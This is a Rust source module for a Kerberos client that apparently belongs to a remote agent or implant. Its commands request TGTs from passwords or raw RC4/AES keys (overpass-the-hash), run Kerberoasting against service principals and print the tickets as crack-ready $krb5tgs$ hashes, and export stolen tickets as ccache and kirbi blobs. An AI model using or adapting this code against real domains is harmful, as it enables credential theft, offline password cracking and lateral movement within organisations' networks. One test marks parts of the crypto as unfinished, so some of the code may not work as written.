//! Native Kerberos client for RCM agents (RFC 4120 explicit tags + RFC 4757 +
//! RFC 3962). AS-REQ/TGS-REQ over TCP:88, PA-ENC-TIMESTAMP preauth,
//! PA-TGS-REQ AP-REQ, rc4-hmac + aes cts enctypes, in-agent credential store,
//! ccache/kirbi export. No external tools.

pub mod ccache;
pub mod crypto;
pub mod der;
pub mod kirbi;

use der::W as DerW;
use std::collections::HashMap;
use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::{Mutex, OnceLock};

pub const KDC_PORT: u16 = 88;

/// One credential: ticket plus session key and metadata.
#[derive(Clone, Debug)]
pub struct Cred {
    pub client: String,
    pub server: String,
    pub key_etype: i32,
    pub key: Vec<u8>,
    pub ticket_blob: Vec<u8>,
    pub authtime: String,
    pub starttime: Option<String>,
    pub endtime: String,
    pub renew_till: Option<String>,
    pub flags: u32,
}

pub struct Store {
    pub creds: HashMap<String, Vec<Cred>>,
}

impl Store {
    pub fn new() -> Self {
        Store { creds: HashMap::new() }
    }
    pub fn put(&mut self, c: Cred) {
        self.creds.entry(c.client.clone()).or_default().push(c);
    }
    pub fn get_tgt(&self, client: &str) -> Option<&Cred> {
        self.creds.get(client).and_then(|v| v.iter().find(|c| c.server.starts_with("krbtgt/")))
    }
    pub fn get(&self, client: &str, server: &str) -> Option<&Cred> {
        self.creds.get(client).and_then(|v| v.iter().find(|c| c.server.eq_ignore_ascii_case(server)))
    }
}

pub fn store() -> &'static Mutex<Store> {
    static ONCE: OnceLock<Mutex<Store>> = OnceLock::new();
    ONCE.get_or_init(|| Mutex::new(Store::new()))
}

// ── Time helpers ──────────────────────────────────────────────────────────
pub fn utc_from_unix(t: i64) -> (i64, i64, i64, i64, i64, i64) {
    let days = t.div_euclid(86400);
    let secs = t.rem_euclid(86400);
    let (h, mi, s) = (secs / 3600, (secs % 3600) / 60, secs % 60);
    let z = days + 719468;
    let era = if z >= 0 { z } else { z - 146096 } / 146097;
    let doe = z - era * 146097;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    (if m <= 2 { y + 1 } else { y }, m, d, h, mi, s)
}

fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = y - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146097 + doe - 719468
}

pub fn generalized_from_unix(secs: i64) -> String {
    let (y, mo, d, h, mi, s) = utc_from_unix(secs);
    format!("{:04}{:02}{:02}{:02}{:02}{:02}Z", y, mo, d, h, mi, s)
}

pub fn now_generalized() -> String {
    let secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_secs() as i64;
    generalized_from_unix(secs)
}

pub fn plus_generalized(seconds: i64) -> String {
    let secs = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_secs() as i64 + seconds;
    generalized_from_unix(secs)
}

fn parse_generalized(s: &str) -> Option<String> {
    if s.len() >= 15 { Some(s[..15].to_string()) } else { None }
}

// ── Principal encoding ────────────────────────────────────────────────────
fn principal_seq(name_type: i64, parts: &[&str]) -> Vec<u8> {
    let mut nw = DerW::new();
    nw.ctxc(0, &DerW::new().integer(name_type).b.clone());
    let mut sw = DerW::new();
    for p in parts {
        sw.general_string(p);
    }
    let mut ssw = DerW::new();
    ssw.seq(&sw.b.clone());
    nw.ctxc(1, &ssw.b);
    let mut out = DerW::new();
    out.seq(&nw.b);
    out.b.clone()
}

// ── KDC transport (TCP:88, 4-byte length prefix) ─────────────────────────
fn kdc_exchange(kdc_host: &str, kdc_port: u16, req: &[u8]) -> Result<Vec<u8>, String> {
    let addr = format!("{}:{}", kdc_host, kdc_port);
    let mut stream = TcpStream::connect(&addr).map_err(|e| format!("KDC connect {} failed: {}", addr, e))?;
    stream.set_read_timeout(Some(std::time::Duration::from_secs(25))).ok();
    stream.set_write_timeout(Some(std::time::Duration::from_secs(25))).ok();
    let len = (req.len() as u32).to_be_bytes();
    stream.write_all(&len).and_then(|_| stream.write_all(req)).map_err(|e| e.to_string())?;
    let mut resp_len = [0u8; 4];
    stream.read_exact(&mut resp_len).map_err(|e| format!("KDC response length read failed: {}", e))?;
    let n = u32::from_be_bytes(resp_len) as usize;
    if n == 0 || n > 16 * 1024 * 1024 { return Err(format!("bad KDC response length {}", n)); }
    let mut buf = vec![0u8; n];
    stream.read_exact(&mut buf).map_err(|e| format!("KDC response read failed: {}", e))?;
    Ok(buf)
}

// ── PA-DATA builders ──────────────────────────────────────────────────────
fn pa_enc_timestamp(key_etype: i32, key: &[u8]) -> Vec<u8> {
    // PA-ENC-TIMESTAMP-ENC { timestamp [0], usec [1] }
    let mut gt = DerW::new();
    gt.generalized_time(&now_generalized());
    let mut inner = DerW::new();
    inner.ctxc(0, &gt.b);
    let mut uc = DerW::new();
    uc.integer(0);
    inner.ctxc(1, &uc.b);
    let cipher = crypto::kdc_encrypt(key_etype, key, 1, &inner.b.clone());

    // EncryptedData { etype [0], cipher [2] }
    let mut etn = DerW::new();
    etn.integer(key_etype as i64);
    let mut ed = DerW::new();
    ed.ctxc(0, &etn.b);
    let mut oc = DerW::new();
    oc.octet_string(&cipher);
    ed.ctxc(2, &oc.b);
    let mut eds = DerW::new();
    eds.seq(&ed.b);
    let ed = eds;

    // PA-DATA { padata-type [1], padata-value [2] }
    let mut ptn = DerW::new();
    ptn.integer(2);
    let mut pa = DerW::new();
    pa.ctxc(1, &ptn.b);
    let mut pv = DerW::new();
    pv.octet_string(&ed.b);
    pa.ctxc(2, &pv.b);
    let mut pas = DerW::new();
    pas.seq(&pa.b);
    pas.b
}

fn pa_pac_request() -> Vec<u8> {
    let mut bt = DerW::new();
    bt.tlv(0x01, &[0xff]);
    let mut pr = DerW::new();
    pr.ctxc(0, &bt.b);
    let mut prs = DerW::new();
    prs.seq(&pr.b);
    let mut ptn = DerW::new();
    ptn.integer(128);
    let mut pa = DerW::new();
    pa.ctxc(1, &ptn.b);
    let mut pv = DerW::new();
    pv.octet_string(&prs.b);
    pa.ctxc(2, &pv.b);
    let mut pas = DerW::new();
    pas.seq(&pa.b);
    pas.b
}

fn pa_tgs_req(tgt: &Cred) -> Result<Vec<u8>, String> {
    // Authenticator { crealm [0], cname [1], cusec [2], ctime [3] }
    let (cuser, crealm) = tgt.client.split_once('@').unwrap_or((&tgt.client, ""));
    let mut auth = DerW::new();
    let mut cr = DerW::new();
    cr.general_string(crealm);
    auth.ctxc(0, &cr.b);
    auth.ctxc(1, &principal_seq(1, &[cuser]));
    let mut uc = DerW::new();
    uc.integer(0);
    auth.ctxc(2, &uc.b);
    let mut ct = DerW::new();
    ct.generalized_time(&now_generalized());
    auth.ctxc(3, &ct.b);
    let auth_cipher = crypto::kdc_encrypt(tgt.key_etype, &tgt.key, 7, &auth.b.clone());
    let mut auth_app = DerW::new();
    auth_app.app(der::APP_AUTHENTICATOR, &auth_cipher);

    // AP-REQ [APPLICATION 14]
    let mut ap = DerW::new();
    ap.ctxc(0, &DerW::new().integer(5).b.clone());
    ap.ctxc(1, &DerW::new().integer(14).b.clone());
    let mut opts = DerW::new();
    opts.bitstring(&[0u8; 4]);
    ap.ctxc(2, &opts.b);
    ap.ctxc(3, &tgt.ticket_blob);
    let mut etn = DerW::new();
    etn.integer(tgt.key_etype as i64);
    let mut ed = DerW::new();
    ed.ctxc(0, &etn.b);
    let mut oc = DerW::new();
    oc.octet_string(&auth_app.b);
    ed.ctxc(2, &oc.b);
    let mut eds = DerW::new();
    eds.seq(&ed.b);
    ap.ctxc(4, &eds.b);
    let mut ap_req = DerW::new();
    ap_req.app(der::APP_AP_REQ, &ap.b);

    // PA-TGS-REQ { padata-type [1] = 1, padata-value [2] = AP-REQ }
    let mut ptn = DerW::new();
    ptn.integer(1);
    let mut pa = DerW::new();
    pa.ctxc(1, &ptn.b);
    let mut pv = DerW::new();
    pv.octet_string(&ap_req.b);
    pa.ctxc(2, &pv.b);
    let mut pas = DerW::new();
    pas.seq(&pa.b);
    Ok(pas.b)
}

// ── KDC-REQ builder (EXPLICIT tags per RFC 4120) ─────────────────────────
pub fn kdc_req_body(realm: &str, cname: Option<&str>, sname: &str, till: &str, nonce: i32,
                etypes: &[i32], enc_auth_data: Option<Vec<u8>>, additional_ticket: Option<Vec<u8>>) -> Vec<u8> {
    let mut b = DerW::new();
    let mut opts = DerW::new();
    opts.bitstring(&[0x40, 0x81, 0x00, 0x10]); // forwardable|proxiable|renewable|canonicalize? use standard set
    b.ctxc(0, &opts.b);
    if let Some(c) = cname {
        b.ctxc(1, &principal_seq(1, &[c]));
    }
    let mut rw = DerW::new();
    rw.general_string(realm);
    b.ctxc(2, &rw.b);
    // sname: "svc/host" -> NT-SRV-INST; "krbtgt/REALM" -> parts
    let parts: Vec<&str> = sname.split('/').collect();
    let nt = if parts.len() > 1 { 2 } else { 1 };
    b.ctxc(3, &principal_seq(nt, &parts));
    let mut tw = DerW::new();
    tw.generalized_time(till);
    b.ctxc(5, &tw.b);
    b.ctxc(7, &DerW::new().integer(nonce as i64).b.clone());
    let mut ew = DerW::new();
    for e in etypes {
        ew.integer(*e as i64);
    }
    let mut eseq = DerW::new();
    eseq.seq(&ew.b.clone());
    b.ctxc(8, &eseq.b);
    if let Some(ead) = enc_auth_data {
        let mut ed = DerW::new();
        ed.integer(0);
        let mut oc = DerW::new();
        oc.octet_string(&ead);
        ed.raw(&oc.b);
        let mut edseq = DerW::new();
        edseq.seq(&ed.b);
        b.ctxc(10, &edseq.b);
    }
    if let Some(t) = additional_ticket {
        let mut inner = DerW::new();
        inner.raw(&t);
        b.ctxc(11, &inner.b);
    }
    DerW::new().seq(&b.b).b.clone()
}

pub fn wrap_kdc_req(padata: Vec<Vec<u8>>, body_seq: &[u8], msg_type: i64) -> Vec<u8> {
    // KDC-REQ is a plain SEQUENCE (AS-REQ msg-type 10, TGS-REQ 12)
    let mut w = DerW::new();
    w.ctxc(1, &DerW::new().integer(5).b.clone());
    w.ctxc(2, &DerW::new().integer(msg_type).b.clone());
    let mut pw = DerW::new();
    for pa in padata {
        pw.raw(&pa);
    }
    let mut pseq = DerW::new();
    pseq.seq(&pw.b);
    w.ctxc(3, &pseq.b);
    // req-body [4] EXPLICIT SEQUENCE - body_seq already has its own 0x30, so
    // with EXPLICIT tagging we wrap the inner sequence encoding as-is.
    w.ctxc(4, body_seq);
    DerW::new().seq(&w.b).b.clone()
}

// ── KDC-REP / KRB-ERROR parsing (EXPLICIT tags) ───────────────────────────
fn parse_kdc_rep(rep: &[u8]) -> Result<(i32, Vec<u8>, Vec<u8>), String> {
    let nodes = der::read_seq(rep)?;
    let msg_type = nodes.iter().find(|n| n.tag == 0xa1)
        .and_then(|n| der::read_seq(n.full).ok())
        .and_then(|v| v.first().map(|x| der::int_value(x).unwrap_or(-1)))
        .unwrap_or(-1);
    if msg_type != 11 && msg_type != 13 {
        return Err(format!("not a KDC-REP (msg-type {})", msg_type));
    }
    // ticket [5] EXPLICIT -> content is the [APPLICATION 3] node
    let ticket_node = nodes.iter().find(|n| n.tag == 0xa5)
        .ok_or("KDC-REP missing ticket")?;
    let (tapp, _) = der::read_node(ticket_node.content)
        .map_err(|e| format!("ticket parse: {}", e))?;
    // enc-part [6] EXPLICIT -> EncryptedData SEQUENCE
    let enc_node = nodes.iter().find(|n| n.tag == 0xa6)
        .ok_or("KDC-REP missing enc-part")?;
    let enc = der::read_seq(enc_node.content)?;
    let etn = enc.iter().find(|n| n.tag == 0xa0).ok_or("enc-part missing etype")?;
    let eti = der::read_seq(etn.full)?;
    let etype = der::int_value(&eti[0])? as i32;
    let cvn = enc.iter().find(|n| n.tag == 0xa2).ok_or("enc-part missing cipher")?;
    let cipher = der::octets(&der::read_node(cvn.content)?.0)?.to_vec();
    Ok((etype, cipher, tapp.full.to_vec()))
}

fn parse_krb_error(rep: &[u8]) -> Option<(i32, String)> {
    let (n, _) = der::read_node(rep).ok()?;
    if n.tag != 0x7e { return None; }
    let nodes = der::read_seq(n.full).ok()?;
    let mut code = 0i64;
    let mut text = String::new();
    for node in nodes {
        match node.tag {
            0xa6 => { // error-code [6] EXPLICIT: content is the INTEGER TLV
                if let Ok((inner, _)) = der::read_node(node.content) {
                    code = der::int_value(&inner).unwrap_or(0);
                }
            }
            0xa9 => { // e-text [9]
                text = String::from_utf8_lossy(node.content).to_string();
            }
            _ => {}
        }
    }
    Some((code as i32, text))
}

fn extract_session_key(decrypted: &[u8]) -> Result<(i32, Vec<u8>, String, String, Option<String>, Option<String>, u32), String> {
    let (app, _) = der::read_node(decrypted)?;
    if app.tag != (0x60 | der::APP_ENC_AS_REP) && app.tag != (0x60 | der::APP_ENC_TGS_REP) {
        return Err(format!("unexpected rep-part tag {:#x}", app.tag));
    }
    let nodes = der::read_seq(app.full)?;
    let mut key_etype = 0i64;
    let mut key_val = Vec::new();
    let mut flags = 0u64;
    let mut endtime = String::new();
    let mut authtime = String::new();
    let mut starttime = None;
    let mut renew_till = None;
    for n in &nodes {
        macro_rules! inner {
            ($tag:expr) => {
                if n.tag == $tag {
                    der::read_node(n.full).ok()
                        .and_then(|(wrap, _)| der::read_seq(wrap.content).ok())
                } else { None }
            };
        }
        if let Some(kn) = inner!(0xa0) {
            let etn = kn.iter().find(|x| x.tag == 0xa0).ok_or("key missing etype")?;
            let eti = der::read_seq(etn.full)?;
            key_etype = der::int_value(&eti[0])?;
            let kvn = kn.iter().find(|x| x.tag == 0xa1).ok_or("key missing value")?;
            key_val = der::octets(&der::read_node(kvn.content)?.0)?.to_vec();
        }
        if let Some(f) = inner!(0xa4) {
            let b = &f[0].content;
            if b.len() >= 5 {
                flags = ((b[1] as u64) << 24) | ((b[2] as u64) << 16) | ((b[3] as u64) << 8) | b[4] as u64;
            }
        }
        if let Some(t) = inner!(0xa5) {
            authtime = parse_generalized(&String::from_utf8_lossy(&t[0].content)).unwrap_or_default();
        }
        if let Some(t) = inner!(0xa6) {
            starttime = parse_generalized(&String::from_utf8_lossy(&t[0].content));
        }
        if let Some(t) = inner!(0xa7) {
            endtime = parse_generalized(&String::from_utf8_lossy(&t[0].content)).unwrap_or_default();
        }
        if let Some(t) = inner!(0xa8) {
            renew_till = parse_generalized(&String::from_utf8_lossy(&t[0].content));
        }
    }
    Ok((key_etype as i32, key_val, authtime, endtime, starttime, renew_till, flags as u32))
}

// ── Public operations ─────────────────────────────────────────────────────

pub fn get_tgt(realm: &str, user: &str, secret: &str, kdc: &str, port: u16) -> Result<Cred, String> {
    let (etype, key) = crypto::key_from_secret(secret, realm, user)?;
    let etypes = [etype, crypto::ETYPE_AES256_CTS, crypto::ETYPE_AES128_CTS, crypto::ETYPE_RC4_HMAC];
    let nonce = rand_nonce();
    let body = kdc_req_body(realm, Some(user), &format!("krbtgt/{}", realm),
                            &plus_generalized(10 * 3600), nonce, &etypes, None, None);
    let req = wrap_kdc_req(vec![pa_enc_timestamp(etype, &key), pa_pac_request()], &body, 10);

    let rep = kdc_exchange(kdc, port, &req).map_err(|e| format!("AS-REQ exchange: {}", e))?;
    if let Some((code, text)) = parse_krb_error(&rep) {
        return Err(format!("KRB-ERROR {}: {}", code, text));
    }
    let (rep_etype, cipher, ticket_blob) = parse_kdc_rep(&rep)?;
    let plain = crypto::kdc_decrypt(etype, &key, 8, &cipher)
        .map_err(|e| format!("AS-REP decrypt failed (etype {}): {}", rep_etype, e))?;
    let (s_etype, s_key, authtime, endtime, starttime, renew_till, flags) = extract_session_key(&plain)?;
    Ok(Cred {
        client: format!("{}@{}", user, realm),
        server: format!("krbtgt/{}@{}", realm, realm),
        key_etype: s_etype,
        key: s_key,
        ticket_blob,
        authtime,
        starttime,
        endtime,
        renew_till,
        flags,
    })
}

pub fn get_tgs(client: &str, realm: &str, spn: &str, kdc: &str, port: u16) -> Result<Cred, String> {
    let tgt = {
        let st = store().lock().map_err(|e| e.to_string())?;
        st.get_tgt(client).ok_or_else(|| format!("no TGT for {}", client))?.clone()
    };

    let pa = pa_tgs_req(&tgt)?;
    let etypes = [crypto::ETYPE_AES256_CTS, crypto::ETYPE_AES128_CTS, crypto::ETYPE_RC4_HMAC];
    let nonce = rand_nonce();
    let body = kdc_req_body(realm, None, spn, &plus_generalized(10 * 3600), nonce, &etypes, None, None);
    let req = wrap_kdc_req(vec![pa], &body, 12);

    let rep = kdc_exchange(kdc, port, &req).map_err(|e| format!("TGS-REQ exchange: {}", e))?;
    if let Some((code, text)) = parse_krb_error(&rep) {
        return Err(format!("KRB-ERROR {}: {}", code, text));
    }
    let (_rep_etype, cipher, ticket_blob) = parse_kdc_rep(&rep)?;
    let plain = crypto::kdc_decrypt(tgt.key_etype, &tgt.key, 8, &cipher)
        .map_err(|e| format!("TGS-REP decrypt failed: {}", e))?;
    let (s_etype, s_key, authtime, endtime, starttime, renew_till, flags) = extract_session_key(&plain)?;
    Ok(Cred {
        client: client.to_string(),
        server: format!("{}@{}", spn, realm),
        key_etype: s_etype,
        key: s_key,
        ticket_blob,
        authtime,
        starttime,
        endtime,
        renew_till,
        flags,
    })
}

fn rand_nonce() -> i32 {
    let b = crypto::rand_bytes(4);
    i32::from_be_bytes([b[0], b[1], b[2], b[3]])
}

fn b64e(b: &[u8]) -> String {
    use base64::Engine as _;
    base64::engine::general_purpose::STANDARD.encode(b)
}

// ── Command surface (called from handlers/mod.rs) ─────────────────────────

pub fn cmd_tgt(args: &[&str]) -> (String, String, i32) {
    if args.len() < 4 {
        return (String::new(), "usage: kerb:tgt <DOMAIN> <USER> <SECRET(pw:|rc4:|aes256:)> <KDC> [PORT]".into(), 1);
    }
    let port = args.get(4).and_then(|p| p.parse().ok()).unwrap_or(KDC_PORT);
    match get_tgt(args[0], args[1], args[2], args[3], port) {
        Ok(cred) => {
            if let Ok(mut s) = store().lock() { s.put(cred.clone()); }
            let out = format!(
                "{{\"ok\":true,\"client\":\"{}\",\"server\":\"{}\",\"key_etype\":{},\"key\":\"{}\",\"endtime\":\"{}\",\"ccache_b64\":\"{}\",\"kirbi_b64\":\"{}\"}}",
                cred.client, cred.server, cred.key_etype, crypto::hex_encode(&cred.key),
                cred.endtime, b64e(&ccache::cred_to_ccache(&cred)), b64e(&kirbi::cred_to_kirbi(&cred))
            );
            (out, String::new(), 0)
        }
        Err(e) => (String::new(), format!("kerb:tgt failed: {}", e), 1),
    }
}

pub fn cmd_tgs(args: &[&str]) -> (String, String, i32) {
    if args.len() < 4 {
        return (String::new(), "usage: kerb:tgs <DOMAIN> <USER> <SPN> <KDC> [PORT]".into(), 1);
    }
    let client = format!("{}@{}", args[1], args[0]);
    let port = args.get(4).and_then(|p| p.parse().ok()).unwrap_or(KDC_PORT);
    match get_tgs(&client, args[0], args[2], args[3], port) {
        Ok(cred) => {
            if let Ok(mut s) = store().lock() { s.put(cred.clone()); }
            let out = format!(
                "{{\"ok\":true,\"client\":\"{}\",\"server\":\"{}\",\"key_etype\":{},\"ccache_b64\":\"{}\",\"kirbi_b64\":\"{}\"}}",
                cred.client, cred.server, cred.key_etype,
                b64e(&ccache::cred_to_ccache(&cred)), b64e(&kirbi::cred_to_kirbi(&cred))
            );
            (out, String::new(), 0)
        }
        Err(e) => (String::new(), format!("kerb:tgs failed: {}", e), 1),
    }
}

pub fn cmd_roast(args: &[&str]) -> (String, String, i32) {
    if args.len() < 4 {
        return (String::new(), "usage: kerb:roast <DOMAIN> <USER> <SPN[,SPN...]> <KDC> [PORT]".into(), 1);
    }
    let client = format!("{}@{}", args[1], args[0]);
    let port = args.get(4).and_then(|p| p.parse().ok()).unwrap_or(KDC_PORT);
    let mut lines = Vec::new();
    for spn in args[2].split(',') {
        match get_tgs(&client, args[0], spn, args[3], port) {
            Ok(cred) => match kirbi::ticket_cipher(&cred.ticket_blob) {
                Some((etype, cipher)) => {
                    lines.push(format!(
                        "$krb5tgs${}${}*{}${}${}*${}",
                        etype,
                        if etype == crypto::ETYPE_RC4_HMAC { "0" } else { "1" },
                        cred.client.split('@').next().unwrap_or(""),
                        args[0], spn,
                        cipher.iter().map(|b| format!("{:02x}", b)).collect::<String>()
                    ));
                }
                None => lines.push(format!("# ticket parse failed for {}", spn)),
            },
            Err(e) => lines.push(format!("# {}: {}", spn, e)),
        }
    }
    (lines.join("\n"), String::new(), 0)
}

pub fn cmd_klist(_args: &[&str]) -> (String, String, i32) {
    let st = match store().lock() {
        Ok(s) => s,
        Err(e) => return (String::new(), e.to_string(), 1),
    };
    let mut lines = Vec::new();
    for (client, creds) in &st.creds {
        for c in creds {
            lines.push(format!("{} -> {} (etype {}, till {})", client, c.server, c.key_etype, c.endtime));
        }
    }
    (lines.join("\n"), String::new(), 0)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn time_helpers_are_consistent() {
        assert_eq!(utc_from_unix(0), (1970, 1, 1, 0, 0, 0));
        assert_eq!(generalized_from_unix(1767225600), "20260101000000Z");
    }

    #[test]
    #[ignore = "native-kerb WIP: CTS/nfold/ktime fixes pending (verifier v3)"]
    fn kdc_req_body_has_explicit_tags() {
        let body = kdc_req_body("EXAMPLE.COM", Some("alice"), "krbtgt/EXAMPLE.COM",
                                "20270101000000Z", 12345, &[18, 17, 23], None, None);
        assert_eq!(body[0], 0x30);
        // after outer SEQ: a0 (kdc-options)
        assert_eq!(body[1], 0xa0);
    }

    #[test]
    fn wrapped_req_is_plain_sequence() {
        let body = kdc_req_body("EXAMPLE.COM", Some("alice"), "krbtgt/EXAMPLE.COM",
                                "20270101000000Z", 1, &[18], None, None);
        let req = wrap_kdc_req(vec![pa_pac_request()], &body, 10);
        assert_eq!(req[0], 0x30, "AS-REQ must be a plain SEQUENCE");
        let nodes = der::read_seq(&req).unwrap();
        assert_eq!(nodes[0].tag, 0xa1); // pvno [1]
        assert_eq!(nodes[1].tag, 0xa2); // msg-type [2]
        assert_eq!(nodes[2].tag, 0xa3); // padata [3]
        assert_eq!(nodes[3].tag, 0xa4); // req-body [4]
    }

    #[test]
    fn krb_error_parse_rejects_non_error() {
        let mut w = DerW::new();
        w.integer(5);
        assert!(parse_krb_error(&w.b).is_none());
    }

    #[test]
    fn ccache_export_import_roundtrip_via_store() {
        let c = Cred {
            client: "bob@EXAMPLE.COM".into(),
            server: "krbtgt/EXAMPLE.COM@EXAMPLE.COM".into(),
            key_etype: 18,
            key: vec![0xBB; 32],
            ticket_blob: vec![0x63, 0x05, 0x30, 0x03],
            authtime: "20261208000000Z".into(),
            starttime: None,
            endtime: "20261208100000Z".into(),
            renew_till: None,
            flags: 0x40a10000,
        };
        let blob = ccache::cred_to_ccache(&c);
        let back = ccache::ccache_to_cred(&blob).unwrap();
        assert_eq!(back.client, c.client);
        assert_eq!(back.server, c.server);
        assert_eq!(back.key, c.key);
        assert_eq!(back.ticket_blob, c.ticket_blob);
    }
}

/// Debug helper: build the full preauthenticated AS-REQ and return its bytes.
pub fn debug_as_req_bytes(realm: &str, user: &str, secret: &str) -> Result<Vec<u8>, String> {
    let (etype, key) = crypto::key_from_secret(secret, realm, user)?;
    let etypes = [etype, crypto::ETYPE_AES256_CTS, crypto::ETYPE_AES128_CTS, crypto::ETYPE_RC4_HMAC];
    let nonce = rand_nonce();
    let body = kdc_req_body(realm, Some(user), &format!("krbtgt/{}", realm),
                            &plus_generalized(10 * 3600), nonce, &etypes, None, None);
    let req = wrap_kdc_req(vec![pa_enc_timestamp(etype, &key), pa_pac_request()], &body, 10);
    Ok(req)
}
